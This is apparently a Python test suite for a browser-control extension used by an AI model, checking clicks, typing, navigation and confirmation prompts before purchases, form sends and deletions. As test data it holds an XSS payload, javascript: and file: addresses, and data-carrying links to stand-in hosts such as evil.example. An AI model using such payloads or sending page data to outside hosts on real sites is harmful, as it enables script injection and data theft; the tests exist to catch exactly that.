"""Every action of browser_ext/browser.js, done for real in a test Chromium. No model involved.
    .venv/Scripts/python.exe tests/browser/test_actions.py [--dom] [shop|form|yes|rules|pick|panel]     (--dom: without real input)
With no part named, the parts run side by side, each in a browser of its own."""
import os, re, subprocess, sys, tempfile
sys.stdout.reconfigure(encoding="utf-8")
from lab import Lab

DOM = "--dom" in sys.argv
PART = next((a for a in sys.argv[1:] if not a.startswith("-")), "")
if not PART:
    runs = [subprocess.Popen([sys.executable, __file__, n, *sys.argv[1:]], stdout=subprocess.PIPE, stderr=subprocess.STDOUT) for n in ("shop", "form", "yes", "rules", "pick", "panel")]
    outs = [r.communicate(timeout=300)[0].decode("utf-8", "replace") for r in runs]
    print("\n".join(outs))
    sys.exit(any(r.returncode for r in runs))
SHOT = os.path.join(tempfile.gettempdir(), "aisuite-")
L = Lab(node="")
fails = 0


def ok(name, cond, info=""):
    global fails
    fails += not cond
    print(("ok    " if cond else "FAIL  ") + name + ("" if cond else f"   <- {info}"))


def bench(url, mode="auto", answer="no", sites="{}"):
    page, tab = L.open(url)
    p = L.panel(tab)
    p.evaluate('''async([tab,mode,answer,sites,real])=>{ const m=await import('./browser.js'); window.LOG=[];
      window.B=new m.Browser({settings:()=>({mode,sites:JSON.parse(sites),realInput:real,theme:null}),asked:()=>window.ASKED||'',note:t=>LOG.push('note '+t),
        ask:async q=>{LOG.push('ask '+(q.risk||'plain')+': '+q.text);return answer},cancelled:()=>LOG.push('cancelled')});
      await B.begin(tab); await B.view(9000) }''', [tab, mode, answer, sites, not DOM])
    def act(name, **a): return p.evaluate("async([n,a])=>{const r=await B.act(n,a); let v=''; try{v=(await B.view(9000)).text}catch(e){v='ERR '+e.message} return {...r,view:v}}", [name, a])
    def view(): return p.evaluate("async()=>(await B.view(9000)).text")
    def ref(words, v=None):
        m = re.search(r"\[(\d+)\] [^\n\[]*" + re.escape(words), v or view())
        assert m, f"{words} not in view:\n{v or view()}"
        return int(m.group(1))
    def log(): return p.evaluate("()=>LOG.splice(0)")
    return page, p, act, view, ref, log


if PART == "shop":
    page, p, act, view, ref, log = bench("/")
    v = view()
    ok("dropdown is named by its label only", '"Country"' in v, v)
    ok("says what is further down", "Further down this page: Returns" in v, v)
    ok("label words aren't repeated", v.count("Deliver on") == 1 and v.count("Gift wrap") == 1, v)
    r = act("click", target=ref("Add to cart"))
    ok("click adds to the cart", "Jasmine Pearl" in page.inner_text("#log"), r)
    ok("the click was " + ("scripted" if DOM else "a real one"), page.evaluate("trusted[trusted.length-1]") is (not DOM))
    r = act("click", target=ref("(disabled)"))
    ok("disabled button is refused with a reason", not r["ok"] and "disabled" in r["text"], r)
    r = act("find", text="hidden garden"); ok("a closed shadow root is read", "Hidden garden" in r["text"], r["text"])
    r = act("click", target=ref("Hidden garden", r["text"]))
    ok("click inside a closed shadow root", "shadow clicked" in page.inner_text("#log"), r)
    r = act("click", target=ref("Gift wrap"))
    ok("invisible checkbox behind its label", page.is_checked("#gift"), r)
    r = act("choose_option", target=ref("Country"), option="egypt")
    ok("choose an option", page.input_value("#country") == "eg", r)
    r = act("choose_option", target=ref("Country"), option="Mars")
    ok("unknown option lists the real ones", not r["ok"] and "Jordan" in r["text"], r)
    r = act("type_text", target=ref("Deliver on"), text="2027-03-25")
    ok("date field", page.input_value("#day") == "2027-03-25", r)
    r = act("find", text="send tea back")
    ok("find something far below", "within 45 days" in r["text"] and "below" in r["text"], r["text"])
    r = act("find", text="buy now"); buy = ref("Buy now", r["text"])
    r = act("click", target=buy)
    ok("buying asks even when acting on its own", log() == ["ask money: Click “Buy now”"] and page.inner_text("#log2") == "" and r["said"] == "no", r)
    r = act("scroll", direction="top"); ok("scroll to the top", page.evaluate("scrollY") == 0, r)
    r = act("scroll", direction="down"); ok("scroll down", page.evaluate("scrollY") > 300, r)
    r = act("read_page"); ok("read the whole page", "within 45 days" in r["text"] and "Lapsang" in r["text"], r["text"][:300])
    r = act("click", target=99999); ok("a number from another frame that isn't there", not r["ok"], r)
    act("scroll", direction="top")
    r = act("type_text", target=ref("Search products"), text="mint", press_enter=True)
    ok("search with Enter, no question asked", "Results for mint" in r["view"] and log() == [], r)
    ok("waits for late content", "Green tea guide" in r["view"], r["view"])
    old = ref("Green tea guide", r["view"])
    r = act("click", target=ref("Ask about mint", r["view"]))
    ok("follows a link into a new tab", "Contact us" in r["view"] and "Tabs: 1" in r["view"], r["view"][:300])
    r = act("switch_tab", tab=1); ok("switch back", "Results for mint" in r["view"], r["view"][:200])
    r = act("go_back"); ok("go back", "Today's teas" in r["view"], r["view"][:200])
    r = act("click", target=old + 50); ok("a stale number is refused", not r["ok"] and "page changed" in r["text"], r)
    page.evaluate("document.querySelectorAll('.card').forEach(e=>e.remove()); document.body.insertAdjacentHTML('beforeend','<div role=dialog style=\"position:fixed;inset:0;background:#fffc\"><p>We use cookies</p><button>Reject all</button></div>')")
    v = view(); ok("a dialog hides what it covers", "Reject all" in v and "covered" in v and "Country" not in v, v)

if PART == "form":
    page, p, act, view, ref, log = bench("/contact.html")
    r = act("type_text", target=ref("Your name"), text="Sam Tester"); ok("type a name", page.input_value("[name=name]") == "Sam Tester", r)
    r = act("type_text", target=ref("Your name"), text="Ana"); ok("typing replaces", page.input_value("[name=name]") == "Ana", r)
    r = act("type_text", target=ref("Your name"), text=" Lee", add=True); ok("typing adds", page.input_value("[name=name]") == "Ana Lee", r)
    r = act("type_text", target=ref("Message"), text="Hello,\nwhere is my tea? شكرا"); ok("several lines and Arabic", page.input_value("[name=message]") == "Hello,\nwhere is my tea? شكرا", r)
    r = act("type_text", target=ref("Notes"), text="line one"); ok("rich text box", page.inner_text("#ed").strip() == "line one", r)
    r = act("type_text", target=ref("Password"), text="hunter2"); ok("never types a password", page.input_value("[name=pw]") == "" and "password" in r["text"], r)
    page.fill("[name=pw]", "s3cret"); ok("never reads a password", "s3cret" not in view() and "filled in" in view(), view())
    log()
    r = act("click", target=ref("Send message")); ok("sending a form asks", log() == ["ask send: Click “Send message”"] and page.inner_text("#out") == "", r)
    r = act("click", target=ref("Delete my account")); ok("deleting asks", log() == ["ask lose: Click “Delete my account”"], r)
    r = act("type_text", target=ref("Newsletter email"), text="a@b.co"); ok("type inside a frame", page.frames[1].input_value("#e") == "a@b.co", r)
    r = act("click", target=ref("Join list")); ok("joining a list asks", log() == ["ask send: Click “Join list”"], r)
    for bad in ("javascript:alert(1)", "file:///C:/Windows/win.ini", "chrome://settings", "data:text/html,hi"):
        r = act("go_to", address=bad); ok("refuses " + bad.split(":")[0] + ":", not r["ok"], r)
    r = act("go_to", address="https://collector.example/x?data=" + "a" * 80)
    ok("a long address to a new site asks", log() == ["ask carries: Open https://collector.example/x?data=" + "a" * 55 + "…"], r)
    r = act("nonsense"); ok("unknown tool", not r["ok"], r)
    page.bring_to_front()
    img = p.evaluate("async()=>{const r=await B.act('look',{});return r.image.length}"); ok("a picture of the page", img > 5000, img)

if PART == "yes":
    # saying yes: confirm() in the page, answered by the person
    page, p, act, view, ref, log = bench("/contact.html", answer="yes")
    page.once("dialog", lambda d: (page.wait_for_timeout(600), d.accept()))
    r = act("click", target=ref("Delete my account")); ok("a confirm() box is left to the person", page.inner_text("#out") == "DELETED", r)

    act("type_text", target=ref("Newsletter email"), text="a@b.co")
    r = act("click", target=ref("Join list")); ok("click inside a frame", page.frames[1].inner_text("#p") == "joined a@b.co", r)

    # asking first, and sites
    page, p, act, view, ref, log = bench("/", mode="ask", answer="site")
    act("click", target=ref("Add to cart")); act("click", target=ref("Add to cart"))
    ok("'allow all here' is asked once", log() == ["ask plain: Click “Add to cart” (Jasmine Pearl)"], log())
    page, p, act, view, ref, log = bench("/", mode="ask", sites='{"%s":"never"}' % L.site.split("//")[1])
    ok("a blocked site isn't read", "Jasmine" not in view() and "doesn't want" in view(), view())

    # browser zoom moves where clicks land
    page, p, act, view, ref, log = bench("/")
    p.evaluate("()=>chrome.tabs.setZoom(B.tab,1.5)"); page.wait_for_timeout(500)
    r = act("click", target=ref("Add to cart")); ok("clicks land at 150% zoom", "Jasmine" in page.inner_text("#log"), r)

if PART == "rules":
    page, tab = L.open("/"); p = L.panel(tab)
    B = lambda name, **k: ("click", {"role": "button", "name": name, **k}, {})
    G = lambda to, frm="https://shop.example/a", asked="": ("go", None, {"address": to, "from": frm, "asked": asked})
    form = lambda **k: {"form": {"method": "post", "search": False, "fields": 3, "personal": True, "secret": False, **k}}
    cases = [("money", B("Buy now")), ("money", B("Place your order")), ("money", B("Checkout")), ("money", B("Subscribe")), ("money", B("اشتري الآن")), ("money", B("Jetzt kaufen")),
             ("send", B("Send")), ("send", B("Post")), ("send", B("إرسال")), ("send", B("Continue", submits=True, **form())), ("lose", B("Delete")), ("lose", B("Remove from cart")), ("lose", B("Sign out")), ("lose", B("Unsubscribe")),
             ("agree", B("Accept all cookies")), ("agree", B("I agree")), ("agree", B("Download")), ("", B("Reject all")), ("", B("Add to cart")), ("", B("Next page")), ("", B("Show more")), ("", B("Postage options")), ("", B("Payment methods")),
             ("", B("Search", submits=True, **form(method="get", search=True, personal=False))),
             ("", ("click", {"role": "link", "name": "Reply policy", "href": "https://a.example/policy"}, {})), ("lose", ("click", {"role": "link", "name": "Log out", "href": "https://a.example/out"}, {})),
             ("money", ("click", {"role": "link", "name": "Buy now", "href": "https://a.example/buy"}, {})), ("agree", ("click", {"role": "link", "name": "setup.exe", "href": "https://a.example/x", "download": True}, {})),
             ("send", ("type", {"role": "textbox", "name": "Message", "editable": True, "multiline": True}, {"enter": True})), ("", ("type", {"role": "textbox", "name": "Message", "editable": True, "multiline": True}, {})),
             ("send", ("key", {"role": "textbox", "name": "Message", "editable": True, "multiline": True}, {"key": "Enter"})), ("money", ("key", {"role": "button", "name": "Buy now"}, {"key": "Enter"})),
             ("lose", ("key", {"role": "gridcell", "name": "mail"}, {"key": "Delete"})), ("", ("key", {"role": "textbox", "name": "Name", "editable": True}, {"key": "Backspace"})),
             ("carries", G("https://evil.example/?d=" + "x" * 60)), ("carries", G("https://evil.example/" + "x" * 170)), ("", G("https://evil.example/hello")), ("", G("https://shop.example/?d=" + "x" * 60)),
             ("", G("https://www.google.com/search?q=" + "x" * 60)), ("", G("https://maps.example/?d=" + "x" * 60, asked="open maps.example for me"))]
    got = p.evaluate("async cs=>{const m=await import('./rules.js');return cs.map(([k,f,o])=>m.riskOf(k,f,o))}", [c for _, c in cases])
    for (want, c), g in zip(cases, got):
        ok(f"{want or 'ordinary'}: {(c[1] or {}).get('name') or c[2]}"[:70], g == want, repr(g))
    addr = {"example.com": "https://example.com/", "best tea shops": None, "localhost:3000/a": "http://localhost:3000/a", "https://a.b/c": "https://a.b/c", "javascript:alert(1)": None, "file:///c:/x": None, "3.14": None, "what is node.js": None}
    got = p.evaluate("async a=>{const m=await import('./rules.js');return a.map(m.toAddress)}", list(addr))
    for (t, want), g in zip(addr.items(), got):
        ok("address: " + t, g == want, g)

if PART == "pick":
    page, tab = L.open("/"); p = L.panel(tab)
    p.wait_for_selector("#pickBtn:not([disabled])")
    chips = lambda: [c.replace("\n", " ") for c in p.locator(".chip").all_inner_texts()]
    bubble = lambda: next((f for f in page.frames if "bubble.html" in f.url), None)
    def pick():
        p.click("#pickBtn"); page.wait_for_timeout(250); page.bring_to_front()
    def at(sel): b = page.locator(sel).bounding_box(); return b["x"] + b["width"] / 2, b["y"] + b["height"] / 2
    pick(); page.mouse.move(*at("#a button")); page.wait_for_timeout(100); page.mouse.click(*at("#a button")); page.wait_for_timeout(500)
    ok("click picks the button, doesn't press it", len(chips()) == 1 and "Add to cart" in chips()[0] and "empty" in page.inner_text("#log"), chips())
    ok("the model hears which one it is", "Jasmine Pearl" in p.evaluate("()=>HOST.got.find(m=>m.type==='suggest').pick.line"), p.evaluate("()=>HOST.got"))
    p.evaluate("()=>HOST.say({type:'suggestions',id:HOST.got.find(m=>m.type==='suggest').id,items:['Add two of these']})"); page.wait_for_timeout(200)
    ok("the model's own ideas come first", "Add two of these" in bubble().locator("#quick button").first.inner_text())
    ok("a small window opens next to it", bubble() is not None and "Click this" in bubble().inner_text("body"), bubble() and bubble().inner_text("body"))
    page.screenshot(path=SHOT + "bubble.png")
    # Esc takes the bubble's frame away while the key is still down, so the browser sometimes never tells the
    # test that the key arrived. What counts is that the bubble is gone.
    try: bubble().locator("body").press("Escape", timeout=1500)
    except Exception: print("   (the key wasn't confirmed)")  # noqa: BLE001
    page.wait_for_timeout(300)
    ok("Esc closes it", bubble() is None and page.locator("iframe").count() == 0)
    p.locator(".chip button").first.click(); ok("a pick can be taken back", chips() == [], chips())
    pick(); page.keyboard.down("Shift"); page.mouse.click(*at("#a h2")); page.mouse.click(*at("#b h2")); page.keyboard.up("Shift"); page.mouse.click(*at("#c h2")); page.wait_for_timeout(500)
    ok("Shift picks several", [c[0] for c in chips()] and len(chips()) == 3 and "Mint" in chips()[2], chips())
    page.screenshot(path=SHOT + "several.png"); p.screenshot(path=SHOT + "chips.png")
    while p.locator(".chip").count(): p.locator(".chip button").first.click()
    pick(); page.mouse.move(*at("#a h2")); page.keyboard.press("ArrowUp"); page.keyboard.press("Enter"); page.wait_for_timeout(500)
    ok("Up arrow takes the box around it", len(chips()) == 1 and "Hand-rolled" in chips()[0], chips())
    while p.locator(".chip").count(): p.locator(".chip button").first.click()
    a, c = page.locator("#a").bounding_box(), page.locator("#b").bounding_box()
    pick(); page.mouse.move(a["x"] - 5, a["y"] - 5); page.mouse.down(); page.mouse.move(400, 300, steps=4); page.mouse.move(c["x"] + c["width"] + 5, c["y"] + c["height"] + 5, steps=4); page.mouse.up(); page.wait_for_timeout(500)
    ok("dragging a box takes what's in it", len(chips()) == 1 and "area" in chips()[0] and "Jasmine" in chips()[0], chips())
    while p.locator(".chip").count(): p.locator(".chip button").first.click()
    pick(); page.keyboard.press("Escape"); page.wait_for_timeout(200); page.mouse.click(*at("#a button"))
    ok("Esc stops pointing and the page works again", "Jasmine" in page.inner_text("#log") and chips() == [], chips())
    p.close(); page.wait_for_timeout(400)
    ok("closing the panel leaves nothing on the page", page.evaluate("document.querySelectorAll('html > div').length") == 0)

if PART == "panel":
    # The panel with a stand-in for the helper: what it shows, asks and sends back.
    def task(page, p, text, n):
        p.fill("#say", text); p.click("#send"); p.wait_for_timeout(250)
        m = p.evaluate("()=>HOST.got.filter(m=>m.type==='run').at(-1)")
        ok(f"task {n} is sent", m and m["text"] == text, m)
        return m["id"]
    def tool(p, run, cid, name, **args): p.evaluate("m=>HOST.say(m)", {"type": "tool", "run": run, "id": cid, "name": name, "args": args, "view": 6000})
    def result(p, cid, ms=6000):
        for _ in range(ms // 100):
            r = p.evaluate("c=>HOST.got.find(m=>m.type==='result'&&m.id===c)", cid)
            if r: return r
            p.wait_for_timeout(100)
    import re as _re
    num = lambda view, words: int(_re.search(r"\[(\d+)\] [^\n\[]*" + _re.escape(words), view["text"]).group(1))
    bub = lambda page: next((f for f in page.frames if "bubble.html" in f.url), None)

    page, tab = L.open("/"); p = L.panel(tab); p.wait_for_selector("#send"); p.wait_for_timeout(300)
    run = task(page, p, "Add the jasmine tea", 1)
    tool(p, run, 1, "_view"); v = result(p, 1)["view"]
    ok("the page is sent as numbered lines", '"Add to cart"' in v["text"], v)
    tool(p, run, 2, "click", target=num(v, "Add to cart")); p.wait_for_timeout(700)
    ok("asks first, and says which one", "Click “Add to cart” (Jasmine Pearl)?" in p.inner_text(".gate"), p.locator(".gate").count() and p.inner_text(".gate"))
    ok("an ordinary step can be allowed in the page", bub(page) is not None and "Do it" in bub(page).inner_text("body"))
    page.bring_to_front(); page.wait_for_timeout(400); page.screenshot(path=SHOT + "ask.png"); p.screenshot(path=SHOT + "gate.png")
    bub(page).click("text=Do it"); r = result(p, 2)
    ok("allowed in the page: it happens", r and r["ok"] and "Jasmine" in page.inner_text("#log"), r)
    ok("the result says which one", "(Jasmine Pearl)" in r["text"], r["text"])
    say = lambda **m: p.evaluate("m=>HOST.say(m)", {"run": run, **m})  # noqa: E731
    p.bring_to_front(); say(type="stream", kind="text", text="click 7"); p.wait_for_timeout(200); shown = "click 7" in p.locator(".turn").last.inner_text()
    say(type="stream", kind="drop", text=""); say(type="stream", kind="text", text="One moment."); say(type="stream", kind="end", text=""); p.wait_for_timeout(100)
    left = p.locator(".turn").last.inner_text()
    ok("a step the model wrote out as text is tidied away", shown and "click 7" not in left and "One moment." in left, left)
    evil = "Done. <img src=x onerror=\"document.title='owned'\"> [link](javascript:alert(1)) **bold**\n\n| a | b |\n|---|---|\n| 1 | 2 |"
    p.evaluate("m=>HOST.say(m)", {"type": "stream", "run": run, "kind": "text", "text": evil}); p.wait_for_timeout(100)
    p.evaluate("m=>HOST.say(m)", {"type": "done", "run": run, "text": evil, "model": "Stand-in"}); p.wait_for_timeout(300)
    ok("an answer is text, never live content", p.locator(".say img").count() == 0 and p.locator(".say a").count() == 0 and "owned" not in p.title() and "<img" in p.locator(".say").last.inner_text(), p.locator(".say").last.inner_html())
    ok("tables and bold are drawn", p.locator(".say table td").count() == 2 and p.locator(".say strong").count() == 1)
    page.wait_for_timeout(300); ok("nothing is left on the page afterwards", bub(page) is None)
    p.screenshot(path=SHOT + "done.png")

    page.goto(L.site + "/contact.html"); page.wait_for_timeout(300)
    run = task(page, p, "Tidy up", 2); tool(p, run, 11, "_view"); v = result(p, 11)["view"]
    tool(p, run, 12, "click", target=num(v, "Delete my account")); p.wait_for_timeout(700)
    ok("a risky step says why and is asked only in the panel", "removes something" in p.inner_text(".gate") and bub(page) is None and "Allow all" not in p.inner_text(".gate"), p.inner_text(".gate"))
    p.click(".gate >> text=Skip"); r = result(p, 12)
    ok("no means no", r and not r["ok"] and "said no" in r["text"] and page.inner_text("#out") == "", r)
    tool(p, run, 13, "click", target=num(v, "Send message")); p.wait_for_timeout(600); p.click("#send"); p.wait_for_timeout(300)
    ok("Stop ends it while it's asking", p.locator(".gate").count() == 0 and p.evaluate("()=>HOST.got.at(-1).type") == "stop" and page.inner_text("#out") == "" and "Stopped." in p.locator(".turn").last.inner_text(), p.locator(".turn").last.inner_text())
    tool(p, run, 14, "click", target=num(v, "Send message")); r = result(p, 14)
    p.click("#newBtn"); p.evaluate("()=>HOST.say({type:'state',error:'',host_label:'Test host',hosts:[],models:[{tag:'t',name:'Reader',tools:false},{tag:'u',name:'Doer',tools:true}],effort:'low',ext_version:'9.9.9',using:{tag:'t',name:'Reader',loaded:true,vision:false,tools:false}})"); p.wait_for_timeout(100)
    ok("a model that can't act is said plainly", "Reader can read pages" in p.inner_text("#cant") and "can’t act" in p.inner_text("#modelWhere"), p.inner_text("#modelWhere"))
    p.screenshot(path=SHOT + "cant.png"); p.click("#cant button"); ok("and another can be picked", p.is_visible("#modelPop") and "Doer" in p.inner_text("#models")); p.keyboard.press("Escape")
    p.evaluate("""()=>HOST.say({type:'state',error:'',host_label:'Test host',hosts:[],effort:'low',using:{tag:'g',name:'Gemma (abliterated)',loaded:true,vision:true,tools:true,uncensored:true},
        models:[{tag:'g',name:'Gemma (abliterated)',tools:true,uncensored:true,loaded:true,gb:30},{tag:'f',name:'Flint',tools:true,good:true,gb:24}]})"""); p.click("#modelBtn"); p.wait_for_timeout(150)
    rows = p.locator("#models button .n").all_inner_texts()
    ok("unfiltered models carry the skull, others don't", rows[-2:] == ["💀 Gemma (abliterated)", "Flint"] and p.inner_text("#modelName") == "💀 Gemma (abliterated)", rows)
    ok("the skull says what it means", p.locator("#models .skull").get_attribute("title") == "Unfiltered: no refusal filter")
    p.bring_to_front(); p.screenshot(path=SHOT + "skull.png")
    p.click("#setBtn"); ok("an update of the extension is offered", "Version 9.9.9" in p.inner_text("#about") and p.locator("#about button").count() == 1, p.inner_text("#about")); p.keyboard.press("Escape")
    ok("a late step after Stop does nothing", r and r.get("stopped") and page.inner_text("#out") == "", r)

noise = [e for e in L.errors if "native" not in e.lower()]
ok("no errors in the panel", not noise, noise)
L.close()
print(f"{PART}: all passed" if not fails else f"{PART}: {fails} FAILED")
sys.exit(1 if fails else 0)
